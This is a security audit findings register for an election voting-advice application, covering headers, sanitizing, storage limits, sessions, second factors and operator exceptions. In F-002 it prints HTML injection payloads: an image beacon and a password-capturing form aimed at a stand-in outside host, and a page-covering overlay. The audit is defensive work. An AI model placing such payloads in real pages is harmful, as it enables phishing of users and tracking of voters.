# Findings

Findings of the security audit, open and closed, numbered in the order found. Each is judged at the commit its register rows name. A finding is closed by a change that makes its register rows `pass`, or set aside by an exception under `POLICY.md` § 8.

**Severity.** _High_: a person with ordinary access, or none, can harm other users or their data. _Medium_: a missing layer of defence, or harm limited to availability or cost. _Low_: a gap in documentation or hygiene.

**State on 2026-12-29:** 43 findings: 4 high, 21 medium, 18 low. 21 are fixed, 12 partly fixed, 5 accepted as exceptions under `POLICY.md` § 8 and 5 open. The status line under each heading says what was done and what is left. ASVS 5.0.0 Level 2: 157 pass, 37 partial, 11 fail, 35 not applicable, 13 the deployment's to meet. AISVS 1.01 Level 2: 18 pass, 8 partial, 12 fail, 128 not applicable, 1 the deployment's. The fixes are in the code; what a deployment still has to apply is named in the status lines.

**State.** _Open_: nothing is built. _Partly fixed_: a part is built and the status line names what is left. _Fixed_: the fix is in the code; a remark on what a fix does not cover may follow. _Accepted_: set aside by an exception with a review date.

| Finding | Title                                                                                                          | Severity | State        |
| ------- | -------------------------------------------------------------------------------------------------------------- | -------- | ------------ |
| F-001   | No security response headers                                                                                   | High     | partly fixed |
| F-002   | A contestant can place forms, images and page-covering elements on a public profile                            | High     | fixed        |
| F-003   | Storage takes any file of any type up to 500 MiB from any contestant                                           | Medium   | fixed        |
| F-004   | Session cookies are readable by script and carry no name prefix                                                | Medium   | accepted     |
| F-005   | No size or shape limits on what a contestant can store in their public row                                     | Medium   | fixed        |
| F-006   | An unused GraphQL interface is listed as exposed                                                               | Low      | fixed        |
| F-007   | The Edge Functions answer any origin                                                                           | Low      | accepted     |
| F-008   | The three applications share one origin in a single-project deployment                                         | Low      | accepted     |
| F-009   | API paths redirect plain HTTP instead of refusing it                                                           | Low      | fixed        |
| F-010   | A password can be changed without the current one                                                              | Medium   | fixed        |
| F-011   | No second factor, not even for administrators                                                                  | High     | fixed        |
| F-012   | The bank sign-in skips three standard token checks                                                             | Medium   | fixed        |
| F-013   | Invitation codes and mailed links: weak storage hash and long lifetimes                                        | Low      | accepted     |
| F-014   | Anonymous callers may call administrative functions and read the API's index                                   | Low      | partly fixed |
| F-015   | No list of words a password must not contain                                                                   | Low      | fixed        |
| F-016   | Sessions have no time limits and cannot be ended from elsewhere                                                | Medium   | partly fixed |
| F-017   | A connected program gets the administrator's whole access                                                      | Medium   | fixed        |
| F-018   | Pages are sent without a character set in the Content-Type header                                              | Low      | fixed        |
| F-019   | No key management policy or inventory of keys and algorithms                                                   | Medium   | fixed        |
| F-020   | Plain HTTP between the load balancer and the container                                                         | Low      | accepted     |
| F-021   | The server may call any outside host                                                                           | Low      | partly fixed |
| F-022   | Personal data is not classified and has no protection rules                                                    | Medium   | open         |
| F-023   | Voters' answers can leave the device without consent in one mode, and can be tied to a research respondent     | Medium   | fixed        |
| F-024   | Voters' answers and signed-in pages stay in the browser                                                        | Medium   | fixed        |
| F-025   | No written time frames for vulnerable dependencies, and no bill of materials                                   | Low      | partly fixed |
| F-026   | Security events are not logged in one place or watched                                                         | Medium   | partly fixed |
| F-027   | AI-written text reaches voters with no review, no label, and can be steered by candidates                      | High     | fixed        |
| F-028   | Nothing screens what goes into the model or bounds what comes out                                              | Medium   | partly fixed |
| F-029   | No inventory of AI components and no tests when the model changes                                              | Low      | open         |
| F-030   | AI use has no spending limit and no lasting usage log                                                          | Low      | partly fixed |
| F-031   | Most personal data has no retention rule, and an account cannot be erased                                      | Medium   | fixed        |
| F-032   | Personal identity codes are kept readable for every bank sign-in                                               | Medium   | fixed        |
| F-033   | A deployer gets no help with the controller's documents, and the privacy page lacks the controller's own facts | Medium   | partly fixed |
| F-034   | Candidates are not told that their texts go to an AI provider in the United States                             | Low      | fixed        |
| F-035   | No guidance for deployments aimed at minors                                                                    | Low      | open         |
| F-036   | AI-written texts are published without the disclosure the AI Act requires                                      | Medium   | fixed        |
| F-037   | The repository's own protections have gaps                                                                     | Medium   | partly fixed |
| F-038   | The AWS reference deployment lacks audit logging and container hardening                                       | Medium   | fixed        |
| F-039   | The organisational half of SOC 2 and ISO 27001 does not exist yet                                              | Medium   | partly fixed |
| F-040   | No way to report a vulnerability, and no steward's policy under the Cyber Resilience Act                       | Medium   | partly fixed |
| F-041   | The count of voter visits can be skipped by the visitor                                                        | Low      | fixed        |
| F-042   | The load balancer's access log keeps the token of a mailed link                                                | Low      | fixed        |
| F-043   | A second-factor code is accepted a second time                                                                 | Low      | accepted     |

**The commits the files name.** `6be8b3771` is the tree the audit read. `11f3ddf80` is the end of the first fixes (wave 1 of `REMEDIATION.md`, built on 2026-12-27). `f8c7ef46a` is the tree the register rows of the later fixes were judged at on 2026-12-29. All three are on the audit's working branch and are not in `main`'s history. `e92228db0` is the commit of `akita-ship-wip` the work was moved onto, and is in it. A verdict judged at one of the first three is re-judged against a commit of `main` at the first review after the merge (`POLICY.md` § 9.4).

**Status of this file before wave 1:** complete for the open source repository at `6be8b3771`: 40 findings, 4 high, 21 medium, 15 low, numbered in the order found. `REMEDIATION.md` gives the order to fix them. ASVS 5.0.0 Level 2: 253 requirements, 132 pass, 38 partial, 35 fail, 35 not applicable, 13 the deployment's to meet. AISVS 1.01 Level 2: 167 requirements, 128 not applicable (no training, no model hosting, no agents, no vector store, no MCP server here), 8 pass, 4 partial, 26 fail, 1 the deployment's. GDPR is in `GDPR.md`, the AI Act in `AI-ACT.md`, the other standards in `OTHER-STANDARDS.md`. No finding lets an outsider read or change another person's stored data today.

## F-001 No security response headers — High

**Status: fixed in code at `11f3ddf80`, one part left open.** The server sets the headers and a Content-Security-Policy, and the `frontend-service` module repeats the static ones at CloudFront. `includeSubDomains` is off unless a deployment sets `hsts_include_subdomains`, so V3.4.1 stays partial at Level 2. The Voter App may still be framed, which publishers use to embed it. A deployment has the CloudFront part after its next Terraform apply.

**Fails:** ASVS V3.4.1 (HSTS), V3.4.3 (Content-Security-Policy), V3.4.4 (`X-Content-Type-Options`), V3.4.5 (Referrer-Policy), V3.4.6 (`frame-ancestors`).

**What.** No response of the application carries any of these headers. `apps/frontend/kit.config.js` sets no `csp`; `src/hooks.server.ts` sets no headers; the CloudFront distribution (`infra/modules/frontend-service/edge.tf`) has no response headers policy. The one exception is `/admin/programs`, which sets `frame-ancestors 'none'` for itself. A search of the repository for each header name finds nothing else.

**Why it matters.** Any page can be framed by another site (clickjacking of the Admin App), a first visit over `http://` is not pinned to HTTPS, and nothing limits what an injected script or element may load or where it may send data. The session cookie is readable by script by design (F-004), so a Content-Security-Policy is the layer that is meant to stand behind the sanitizer.

**Fix (small).** A CloudFront response headers policy in the `frontend-service` module for HSTS (one year, subdomains), `nosniff`, `Referrer-Policy: strict-origin-when-cross-origin` and `frame-ancestors 'none'`; SvelteKit's `kit.csp` in nonce mode for scripts, with `object-src 'none'`, `base-uri 'none'` and the Supabase, storage and analytics origins named. The project's theme `<style>` and uploaded fonts need a place in the policy. A unit test that asserts the headers on a built server's response.

## F-002 A contestant can place forms, images and page-covering elements on a public profile — High

**Status: fixed at `11f3ddf80`.** Contestants' text goes through the strict sanitizer profiles; the four payloads are unit tests.

**Fails:** ASVS V1.3.1, V1.3.3 (partial).

**What.** A signed-in candidate may update `info` on their own row (`303-column-grants.sql:38-50`), directly through the database's REST interface, so no form check applies. The Voter App renders it with `{@html sanitizeHtml(nakedEntity.info)}` (`dynamic-components/entityDetails/EntityInfo.svelte:62`). `sanitizeHtml` (`lib/utils/sanitize.ts:9`) uses DOMPurify's whole HTML profile. Run against this sanitizer, these pass unchanged: `<img src="https://other.example/px.gif">`, `<form action="https://other.example"><input type="password">…</form>`, `<div style="position:fixed;inset:0;z-index:9999">…</div>`, `<video src=… autoplay>`. Scripts, iframes and `javascript:` links are removed. The same sanitizer renders candidates' text answers and link lists (`components/infoAnswer/InfoAnswer.svelte`).

**Why it matters.** A candidate, or anyone who takes over a candidate's account, can cover their profile page with a fake sign-in or survey form that posts to their own server, or load an image from their own server and so learn the address and time of every voter who opens the profile. No script is needed for either. Not reproduced in a browser yet; confirmed from the code and by running the sanitizer.

**Fix (small).** Render contestant-written text with the strict sanitizer that already exists for project content (`sanitizeContentHtml`: a dozen text elements, links to `http(s)`, `mailto` and `tel` only, no `style`, no images, no forms), or as plain text. Keep the wide profile only for text an administrator wrote, or drop it. A unit test with the four strings above.

## F-003 Storage takes any file of any type up to 500 MiB from any contestant — Medium

**Fails:** ASVS V5.2.1, V5.2.2, V1.3.4 (partial).

**What.** The buckets are created with a size limit of 500 MiB per object and no `allowed_mime_types` (`400-storage.sql:60-69`). The insert policy lets a contestant write under their own entity's folder in the public bucket (`entity_insert_public_assets`). The extension allowlist and the image-type check live only in the application's upload helper (`adapters/supabase/utils/entityImageUpload.ts`, `lib/admin/imageUpload.ts`), which a direct call to the Storage interface does not pass through. The careful SVG sanitizer (`server/branding/sanitizeSvg.ts`) guards the branding uploads only.

**Why it matters.** A contestant can use the deployment as public file hosting for anything, including HTML or scripted SVG served from the storage host, and can run up storage and transfer cost without limit on the number of objects.

**Fix (small).** `allowed_mime_types` on both buckets (the image types, WOFF2 for fonts, and the video and caption types where a project uploads them), a per-object limit of a few MiB for entity folders (a policy predicate on `metadata->>'size'`, or a separate bucket), and a cap on objects per entity folder.

**Status (2026-12-27): fixed for contestants' uploads, open for administrators' until the update below.** An entity's editor uploads only to a path the database issued for one field (`request_upload_slot`, migration 00098): the insert policies of entity scope admit no other path, a trigger on `storage.objects` refuses an object at that path over the field's limit (20 MiB, or an image question's lower `custom_data.maxUploadBytes`) or of a type other than an image, and a slot's path can be stored only in the field it was issued for. One open slot per entity and field; asking again removes the earlier upload unless the row uses it. Still open: the buckets set no `allowed_mime_types`, because administrators upload fonts, video and captions there; each bucket limits one object to 20 MiB; the stored type is the one the uploader declares, not one read from the bytes; an administrator's uploads have no limit below the bucket's; the trigger on `storage.objects` is untested on a hosted project. **Update (2026-12-29, migration `00105`): administrators' uploads are limited too.** The trigger judges every object of the two buckets: outside a slot the declared type must be a raster or SVG image, a WOFF2 font, WebVTT captions, a PDF or an MP4 or WebM video, within that type's size limit (20 MiB, 1 MiB, 2 MiB, 1 MiB, and 20 MiB for a PDF and for a video; `private.enforce_upload_limits`). Left: the type is the declared one, and the trigger is untested on a hosted project.

## F-004 Session cookies are readable by script and carry no name prefix — Medium

**Fails:** ASVS V3.3.1, V3.3.3, V3.3.4.

**What.** The Supabase session cookies are written with `httpOnly: false` (`lib/supabase/server.ts:33`), deliberately: the browser client reads them to call the database directly, and two layouts forward them into the page data. No cookie uses the `__Host-` or `__Secure-` prefix (`lib/cookies/index.ts`; the Supabase cookie's name is the library's `sb-…-auth-token`).

**Why it matters.** Any script injection becomes a session theft, of an administrator's session included. That is the standard trade-off of a browser that talks to Supabase directly; it is acceptable only with a strict Content-Security-Policy and a strict sanitizer behind it, and both are missing today (F-001, F-002).

**Fix.** Fix F-001 and F-002 first. Then decide, as an architecture question: keep the direct browser client and record the exception with CSP as its compensating control, or move signed-in reads and writes behind the server so the cookie can be `HttpOnly` (large). The prefix: rename the application's own cookies to `__Host-…` (small; `assert:cookie-names` already lists them) and set the Supabase client's `cookieOptions.name`.

**Exception accepted by the operator on 2026-12-28 under `POLICY.md` § 8, review by 2027-06-28.** _Rule set aside:_ ASVS V3.3.4 (`HttpOnly` on the session cookie). _Reason:_ the browser talks to Supabase directly with the user's session, which row-level security is built around; putting every signed-in read and write behind the server is a rewrite of the data layer. _What limits the risk:_ the Content-Security-Policy and the strict sanitizer of contestants' text (F-001, F-002, fixed) remove the known ways to run script on the page; sessions end on a password change; administrators need a second factor. The cookie name prefix (`__Host-`) is small and still open. _Accepted by:_ the operator. _Review by:_ 2027-06-28.

## F-005 No size or shape limits on what a contestant can store in their public row — Medium

**Fails:** ASVS V2.2.1, V2.4.1 (partial), V2.1.3 (partial).

**What.** A candidate may update `info`, `custom_data`, `short_name`, `first_name`, `last_name`, `color`, `image` and `answers` on their own row. `answers` is validated against the question's type and `color` against a shape, but nothing in the database bounds the length of `info`, of `custom_data`, of the names or of a text answer and its explanation (`102-entities.sql`, `105-answers.sql`, `011-validation-functions.sql` hold no length check; `feedback` and `support_tickets` do). `custom_data` has no shape check at all.

**Why it matters.** Every voter's browser downloads every candidate of their constituency. One candidate storing megabytes in their row slows or breaks the results for all of them, in the last days before an election if they choose. The application's own forms limit lengths, but the database accepts a direct call.

**Fix (small to medium).** Check constraints or a trigger: byte limits on each text column and on the whole of `answers` and `custom_data`, an allowlist of `custom_data` keys a contestant may write, and a per-text-answer limit taken from the question's settings with a default.

**Status (2026-12-27): size limits fixed in the code (migration `00099_entity_size_limits.sql`); the shape of `custom_data` was open until the update below.** A trigger on the four entity tables refuses, for every writer, a first or last name over 400 bytes, a name, short name, colour or image over 4 KiB, `info` or `custom_data` over 64 KiB, one answer over 64 KiB and all answers over 1 MiB. A column is judged only when a write changes it. Not built: an allowlist of the `custom_data` keys a contestant may write, and a per-question limit on a text answer. **Update (2026-12-29, migration `00105`): closed.** A contestant no longer writes `custom_data` at all (the application never did; an administrator still does), `subtype` is bounded, and `71-write-limits.test.sql` fails when a text or JSON column a contestant may update has no limit. A per-question limit on a text answer below the general 64 KiB is not built.

## F-006 An unused GraphQL interface is listed as exposed — Low

**Status: fixed at `11f3ddf80`.** The API serves the `public` schema only. A hosted project has it after its next Terraform apply.

**Fails:** ASVS V4.3.2 (partial).

**What.** `graphql_public` is among the schemas the API exposes (`apps/supabase/supabase/config.toml:16`, `infra/modules/supabase/hosted-settings.json` `db_schema`). The application never calls GraphQL. On the local stack the endpoint answers every query with "pg_graphql extension is not enabled", so nothing is reachable there. Whether a hosted project has the extension on depends on how the project was created, and could not be read from this session.

**Why it matters.** Where the extension is on, it is a second query language over the same tables, with introspection, that nobody tests or watches. Row-level security still applies.

**Fix (small).** Remove `graphql_public` from the exposed schemas in both files, and add a check to the deployment guide that `pg_graphql` is off in the hosted project.

## F-007 The Edge Functions answer any origin — Low

**Fails:** ASVS V3.4.2 (partial).

**What.** `functions/_shared/cors.ts` sets `Access-Control-Allow-Origin: *` on every function's answer. No cookie is involved (callers send a bearer header), so this is not a session risk; the standard asks that a wildcard never accompany sensitive content, and `account-access` answers questions about codes and addresses.

**Fix (small).** Answer with the request's origin only when it is one of the deployment's own (the served project's verified hosts, which the functions already resolve), and with no CORS header otherwise.

**Exception accepted by the operator on 2026-12-28 under `POLICY.md` § 8, review by 2027-06-28.** _Rule set aside:_ ASVS V3.4.x (no wildcard origin on sensitive answers). _Reason:_ the functions take a bearer token and no cookie, so another site's script cannot use a visitor's session; an allowlist needs the functions to look the caller's origin up among every project's hosts before the request names a project. _What limits the risk:_ the functions that answer questions about codes and addresses are rate limited and answer the same for a known and an unknown address. _Accepted by:_ the operator. _Review by:_ 2027-06-28.

## F-008 The three applications share one origin in a single-project deployment — Low

**Fails:** ASVS V3.5.4 (partial).

**What.** In `single` mode the Voter App, the Contestant App and the Admin App are served from one hostname, so content shown to voters and an administrator's session live in the same origin. In `host` mode the Admin App has the central host to itself.

**Why it matters.** It makes every injection in voter-facing content (F-002) a risk to administrators.

**Fix.** Document `host` mode, or a separate admin hostname, as the recommended production shape; decide whether `single` mode should refuse to serve the Admin App on the voters' host (medium).

**Exception accepted by the operator on 2026-12-28 under `POLICY.md` § 8, review by 2027-06-28.** _Rule set aside:_ ASVS V3.6.x (separate origins for applications of different trust). _Reason:_ a small deployment runs on one hostname. _What limits the risk:_ `host` mode serves the Admin App on its own central hostname and is the recommended production shape; framing of the signed-in apps is forbidden; administrators need a second factor. The deployment guide should say so in its first section, which is still open. _Accepted by:_ the operator. _Review by:_ 2027-06-28.

## F-009 API paths redirect plain HTTP instead of refusing it — Low

**Status: fixed in Terraform at `11f3ddf80`.** `/api/*` is HTTPS-only at CloudFront. A deployment has it after its next apply.

**Fails:** ASVS V4.1.2.

**What.** Both CloudFront behaviours use `viewer_protocol_policy = "redirect-to-https"` (`infra/modules/frontend-service/edge.tf:116,126`), `/api/*` included. A client that sends a bearer token or form over plain HTTP gets a redirect after the data has already crossed the network in clear.

**Fix (small).** A behaviour for `/api/*` with `https-only`. With HSTS (F-001) browsers stop making the plain request at all.

## F-010 A password can be changed without the current one — Medium

**Fails:** ASVS V6.2.3, V7.5.1.

**What.** The password form sends only the new password (`supabaseDataWriter.ts:265`), and the hosted setting `security_update_password_require_reauthentication` is `false`. The authentication guide lists this as an accepted residual.

**Why it matters.** Anyone holding a live session, on a shared computer or through a stolen session cookie (F-004 makes the cookie readable by script), can take the account over for good.

**Fix (small to medium).** Ask for the current password on the change form when the account has one, or turn on the auth service's reauthentication. The set-password gate after a mailed link stays as it is, since the link is the proof there.

**Status (2026-12-27): fixed in the code.** The auth service asks for the current password when a session that began with a password changes it (`require_current_password` locally, `security_update_password_require_current_password` hosted, applied by Terraform), and the Contestant App's settings page has the field. A session a mailed link began needs none, so the reset page and the set-password gate work as before (measured against the local auth service). The hosted setting's name is taken from the Supabase CLI and has not been applied to a hosted project.

## F-011 No second factor, not even for administrators — High

**Status: fixed in the code (migration `00095_admin_second_factor.sql`); in use on the operator's hosted service since 2026-12-28.** An administrator gives a six-digit code from an authenticator app (TOTP) after the password or the mailed link. Every user of the Admin App is asked by default; a deployment can narrow it to the holders of a global grant (`BOOTSTRAP_ADMIN_SECOND_FACTOR=global`). The rule is the database's: until the session is at assurance level 2, `user_can` and `user_has_account_grant` count none of the caller's global, account and project grants. Proven by 17 database tests and a browser test of the set-up and the next sign-in. _Left open:_ there are no recovery codes, so a lost device is reset by an operator (operations guide, § A lost second factor); a hosted project has TOTP after its next Terraform apply, which must come before the application update; whether a connected program's token carries the second factor is untested, and without it such a program has no administrative access for a user who is asked for one; TOTP is not phishing-resistant, which Level 2 does not ask for.

**Fails:** ASVS V6.3.3.

**What.** MFA is off in the hosted settings (`mfa_totp_enroll_enabled`, `mfa_totp_verify_enabled` false) and no page enrols a factor. An administrator signs in with a password or a mailed link alone.

**Why it matters.** An administrator can change questions, candidates' data and what voters see during an election. One phished or reused password is enough. For Level 2 this is a plain requirement.

**Fix (medium).** TOTP through Supabase Auth for the Admin App: enrolment page, a challenge at sign-in, a database rule that Admin grants count only in a session of assurance level 2, and recovery through another administrator. Contestants stay single-factor: see the decision below.

**Decision (operator, 2026-12-27): contestants stay single-factor.** A candidate or a party's representative signs in with a password, a mailed link or the bank sign-in, and is not asked for a second factor. This sets ASVS V6.3.3 aside for contestants only, as an exception under `POLICY.md` § 8. _Reason:_ contestants are many, use the application for a short time before one election, and a second factor would keep a share of them from answering. _What limits the risk:_ a contestant can change only their own profile and answers; the bank sign-in is offered where a deployment has it; a password is checked against breached-password lists; answers can be locked before the election. _Accepted by:_ the operator. _Review by:_ 2027-06-27. The decision does not cover administrators or the hosted service's staff, for whom the finding stands.

**Note (2027-01-02): what the exception covers now.** A project can ask its contestants for a second factor with the app setting `access.contestantSecondFactor` (`off`, `optional` or `required`; `off` by default), and a deployment can set a floor no project goes below. The stricter of the two holds, and the database enforces it. The exception therefore covers only the projects whose effective value is not `required`.

## F-012 The bank sign-in skips three standard token checks — Medium

**Status: fixed at `11f3ddf80`.** The callback compares the nonce, the verifiers name RS256, and the flow uses PKCE. PKCE has not been tried against the live identity provider.

**Fails:** ASVS V10.5.1; partial V9.1.2, V6.8.4.

**What.** (1) The authorize endpoint creates a `nonce`, sends it and stores it in a cookie, but the callback clears the cookie without comparing it with the ID token's `nonce`. (2) `jose.jwtVerify` in `identity-callback/index.ts:344` binds audience and issuer but names no allowed algorithms. (3) No `acr_values` is requested and no `acr` claim is checked, so the strength of the identification is whatever the provider's application settings allow. PKCE is not used either; the signed `state` and the confidential client (private key JWT) cover what ASVS asks of the code flow.

**Why it matters.** The nonce is what ties an ID token to the browser session that asked for it. Without the comparison, a token obtained in one session could be replayed in another if an attacker can inject an authorization code. The other two are defence in depth.

**Fix (small).** Pass the nonce to `identity-callback` and compare it; add `algorithms: ['RS256']` (or the provider's set); add PKCE (`S256`); request and check `acr` if the deployment needs strong identification only.

## F-013 Invitation codes and mailed links: weak storage hash and long lifetimes — Low

**Fails:** ASVS V6.5.2, V6.5.5; partial V6.4.1.

**What.** An invitation code has 60 bits of randomness and is stored as an unsalted SHA-256 (`305-invitations.sql:25-40`); the standard asks for a password-storage hash below 112 bits. An invitation may have no expiry (`expires_at` null). Mailed sign-in and recovery links live 3600 seconds (`mailer_otp_exp`), where the standard's ceiling for out-of-band codes is 10 minutes.

**Why it matters.** A leaked database would let an attacker test code guesses offline, though 2^60 guesses is still far out of practical reach. A mailed link that lives an hour gives a longer window to anyone reading the mailbox.

**Fix (small).** Lengthen the code to 112 bits or more for links (keep a short typed form only if needed), require an expiry on code invitations, and decide the mailed link's lifetime on purpose: 10 to 15 minutes, or a documented exception since people open mail late.

**Decision (operator, 2026-12-27): a mailed link lives 60 minutes.** The lifetime of mailed sign-in and recovery links stays at 3600 seconds. This sets the 10-minute ceiling of ASVS V6.5.5 aside, as an exception under `POLICY.md` § 8. _Reason:_ candidates and administrators often open their mail well after asking for a link, and a link that has run out sends them back to ask again. _What limits the risk:_ a link works once; it is verified only when the reader presses Continue on the confirm page, so a mail scanner that opens it does not use it up; a new request replaces the earlier link. _Accepted by:_ the operator. _Review by:_ 2027-06-27.

**Decision (operator, 2026-12-29): the code keeps its length, and always expires.** An invitation code keeps 60 bits of randomness and its unsalted SHA-256. This sets ASVS V6.5.2 aside, as an exception under `POLICY.md` § 8. _Reason:_ a code is typed from paper, and one of 112 bits is about 23 characters. _What limits the risk:_ guessing 60 bits is out of practical reach; the functions that take a code are rate limited; a code now always expires. _Accepted by:_ the operator. _Review by:_ 2027-06-29. A code invitation created without an expiry expires after 30 days, and one stated more than 180 days ahead is refused (migration `00103_code_invitations_expire.sql`); a stored open code invitation without an expiry gets 180 days from the update. With this the finding is closed.

## F-014 Anonymous callers may call administrative functions and read the API's index — Low

**Status: mostly fixed at `11f3ddf80`.** Migration 00094 revokes the administrative functions from anonymous callers and a database test fixes the list they may call. The API's index is still readable with the publishable key (V13.4.5 stays partial).

**Fails:** ASVS V8.2.1 (partial); also V13.4.

**What.** The `anon` role holds EXECUTE on `bulk_import`, `bulk_delete` and their helpers, and the REST root lists 17 tables and 31 functions to anyone with the public key. Tested on a local stack: an anonymous `bulk_delete` deleted nothing, anonymous PATCH and DELETE changed nothing, because the functions run with the caller's rights under row-level security.

**Why it matters.** Nothing is gained today. It leaves the whole protection to row-level security alone, and it gives a map of the interface to anyone.

**Fix (small).** Revoke EXECUTE from `anon` on every function a voter never calls, keep it for `authenticated`, and add a pgTAP test listing the functions `anon` may call.

## F-015 No list of words a password must not contain — Low

**Fails:** ASVS V6.1.2, V6.2.11.

**What.** The password rule checks length (8) and that the password is not the user name. The breached-password check is on in the hosted settings. There is no documented list of context words (the organisation's, the product's, the election's name) and no check against one.

**Fix (small).** A short list in the settings (product name, deployment name, project name) checked by `passwordValidation.ts`, and its mention in the policy.

**Status (2026-12-28): fixed in the code.** `passwordValidation.ts` refuses a password that contains a word of four characters or more from the product's list (`productContextWords`: openvaa, vaalikone, valkompass, valgkompas) or from the application's name as the project sets it (`dynamic.appName`), compared without case. The rule runs in the browser like the other rules of that file; the server side stays Supabase Auth's length rule and its breached-password check. Open: the election's and the publisher's names are not on the list.

## F-016 Sessions have no time limits and cannot be ended from elsewhere — Medium

**Fails:** ASVS V7.1.1, V7.1.2, V7.3.1, V7.3.2, V7.4.3, V7.4.5, V7.5.2; partial V7.4.1, V7.4.2.

**What.** No inactivity timeout and no maximum session lifetime is configured, so a refresh token keeps a session alive without end. Every sign-out uses `scope: 'local'`: there is no "sign out everywhere", a password change keeps the other sessions, a user cannot see their sessions, and an administrator cannot end another user's. After a sign-out or an account's removal, an access token already issued works for up to an hour. The documentation does not state lifetimes or how many parallel sessions are allowed.

**Why it matters.** A session left on a shared or lost device stays usable indefinitely, and there is no in-app way to cut off a compromised account at once.

**Fix (medium).** Set a timebox and an inactivity timeout in the hosted settings (for example 12 hours and 1 hour for the Admin App's deployment; these are Supabase Pro settings), sign out other sessions on a password change, add "sign out everywhere" to both apps and an admin action that ends a user's sessions, shorten `jwt_exp` if the hour is too long, and document the choices.

**Status (2026-12-29): session limits set, sign-out everywhere open.** A password change ends the account's other sessions. By the operator's decision (2026-12-29) a session ends after 8 hours without use and 7 days after the sign-in at the latest (`sessions_inactivity_timeout` and `sessions_timebox` in the hosted settings, in hours; `[auth.sessions]` locally); both need a paid Supabase plan and take effect at the deployment's next Terraform apply. Open: "sign out everywhere" in both apps, an administrator ending another user's sessions, and the documented lifetimes.

## F-017 A connected program gets the administrator's whole access — Medium

**Status (2026-12-29): fixed at `e92228db0`, not checked on a hosted project.** A connected program's token names a database role with no rights, so the API, Storage and Realtime refuse it by themselves. Only the listed request kinds, sent with the server's secret, get through, limited to the projects the administrator picked and read-only unless they chose otherwise; a removed program is refused at its next request. On top of that, a program is allowed only by a session that has passed the second factor where one is required, and an AI-written text a program stores waits for a person's approval like any other. The text below describes the state before the fix.

**Fails:** ASVS V10.3.2 (partial).

**What.** With `CONNECTED_PROGRAMS=true`, a program the administrator allows receives a token that the database treats exactly as the administrator. The token's `client_id` is read by the frontend (`verifiedToken.ts`) but no database rule uses it, and OAuth scopes do not narrow access. A removed program's token works until it expires, up to an hour. The feature is off by default.

**Why it matters.** The consent page is the only limit. A program meant to import candidates can equally delete a project or read support tickets.

**Fix (medium).** A database rule keyed on the token's `client_id`: what each registered program may do, checked in `user_can`, and a removed program refused at once. Until then the consent page's caution text and the policy should say plainly that access is total.

## F-018 Pages are sent without a character set in the Content-Type header — Low

**Status: fixed at `11f3ddf80`.**

**Fails:** ASVS V4.1.1.

**What.** SvelteKit answers pages with `content-type: text/html`, without `charset=utf-8`. The document itself declares UTF-8 in a meta tag.

**Fix (small).** Set the header in `hooks.server.ts` for HTML answers, or in the CloudFront response headers policy that F-001 adds.

## F-019 No key management policy or inventory of keys and algorithms — Medium

**Fails:** ASVS V11.1.1, V11.1.2; partial V11.4.1.

**What.** Nothing states which keys exist (the identity-callback secret, the bank sign-in's signing and encryption keys, the CloudFront origin secret, Supabase's API and JWT keys, SMTP credentials), who holds them, how long they live or how they are rotated. The provider keys' size is the operator's choice; 2048-bit RSA is below the 128-bit level the standard asks. The ID token's decryption takes the key-wrap algorithm from the token's own header and falls back to `RSA-OAEP` (`identity-callback/index.ts:319`).

**Fix (small to medium).** A key table in `security/` (key, purpose, algorithm, where stored, owner, rotation interval, how to rotate), a rotation runbook in the deployment guide, 3072-bit RSA required for new provider keys, and the decryption pinned to `RSA-OAEP-256`.

**Status (2026-12-27): fixed in the code.** The key table is `security/KEYS.md`, with intervals the operator accepted on 2026-12-27. The rotation runbook existed already in the operations guide; it now has `infra/scripts/rotate-secret.sh`, which runs and checks seven procedures and is tested against stand-ins of the tools, not yet against a live deployment. The `identity-callback` function accepts `RSA-OAEP-256` alone as the ID token's key wrap; the frontend's shared decryption accepts `RSA-OAEP-256` alone too. The 3072-bit rule is written in the key table; no code enforces it.

## F-020 Plain HTTP between the load balancer and the container — Low

**Fails:** ASVS V12.3.1, V12.3.3 (partial).

**What.** CloudFront reaches the load balancer over TLS, but the target group speaks HTTP to the container (`infra/modules/frontend-service/origin.tf:64-65`). The traffic stays inside the deployment's own VPC and security groups.

**Fix.** Accept and record as an exception (usual for ECS behind a load balancer), or terminate TLS in the container with a certificate the load balancer trusts (medium).

**Exception accepted by the operator on 2026-12-28 under `POLICY.md` § 8, review by 2027-06-28.** _Rule set aside:_ ASVS V12.3.x (encrypted traffic between internal components). _Reason:_ the load balancer and the container share a private network, the usual arrangement for ECS behind a load balancer. _What limits the risk:_ the container's security group admits traffic from the load balancer only, and the public side is HTTPS-only. _Accepted by:_ the operator. _Review by:_ 2027-06-28.

## F-021 The server may call any outside host — Low

**Fails:** ASVS V13.2.4, V13.2.5, V15.3.2 (partial).

**What.** The container's security group allows outbound traffic to any address on port 443, and there is no list of the outside systems the server is meant to reach (Supabase, the identity provider, PostHog, the LLM provider, SES). Two server fetches refuse redirects; the others follow them.

**Fix (small).** List the permitted hosts in `security/SYSTEM.md`, set `redirect: 'error'` or `'manual'` on the remaining server-side fetches, and consider a network firewall or proxy allowlist for deployments that need it.

**Status (2026-12-27): the list is written, the code is as it was.** `SYSTEM.md` § Outside hosts lists the hosts the server and the functions are meant to reach. The analytics forward refuses redirects; the identity provider's calls go through its client library and the model provider's through the AI SDK, which follow them. No network allowlist is built.

## F-022 Personal data is not classified and has no protection rules — Medium

**Fails:** ASVS V14.1.2, V14.2.4; partial V14.1.1.

**What.** `security/SYSTEM.md` now lists the personal data the system holds, but no protection level is assigned and no rule says how each level is encrypted, retained, logged and accessed.

**Fix.** Write the classification beside the retention rules of `RETENTION.md`, with the GDPR analysis (`GDPR.md`) as its source; the policy then carries both.

## F-023 Voters' answers can leave the device without consent in one mode, and can be tied to a research respondent — Medium

**Status: fixed in the code, the legal basis of `free` mode left to the deployer.** A research `trackingId` is sent only under a granted consent, in `free` mode too, where a tab that holds one is now shown the prompt (`mayAttachTrackingId`, `shouldShowVoterPrompt`), and a holder's refusal there stops every event but the pageview (`maySendEvents`). In `free` mode the relay rounds the time of every sensitive event down to the hour. The Admin App's hint on the setting says what `free` sends. By the operator's decision (2026-12-27) a deployment can set `ANALYTICS_RESEARCH_PRIOR_CONSENT=true`, off by default, for a research prototype whose participants consented beforehand: a held `trackingId` then counts as the consent; the analytics guide carries the GDPR warning. With `PROJECT_RESOLUTION=host` the value `true` is a configuration problem and is not in force, since it would count for every project the deployment serves. Left open: whether `free` mode has a lawful basis at all is a legal question for each deployer; the rounding weakens, and does not remove, regrouping on a very quiet site.

**Fails:** ASVS V14.2.3 (partial); GDPR Articles 6 and 9 (to be read by a lawyer).

